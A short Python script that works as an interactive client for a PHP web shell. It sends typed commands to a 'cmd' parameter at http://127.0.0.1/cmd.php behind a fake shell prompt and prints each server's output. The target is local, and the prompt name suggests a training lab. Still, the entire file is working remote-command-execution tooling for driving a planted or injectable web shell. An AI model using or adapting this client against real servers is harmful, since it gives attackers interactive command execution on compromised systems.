import requests
from bs4 import BeautifulSoup

url = 'http://127.0.0.1/cmd.php'
params = {
    'cmd': 'date'
}
while True:
    CMD = input('[soldesk@localhost ~]$ ')
    params = {'cmd': CMD}
    resp = requests.get(url, params=params)
    # print(resp.headers)
    # print(resp.text)
    soup = BeautifulSoup(resp.content, 'html.parser')
    print(soup.pre.string)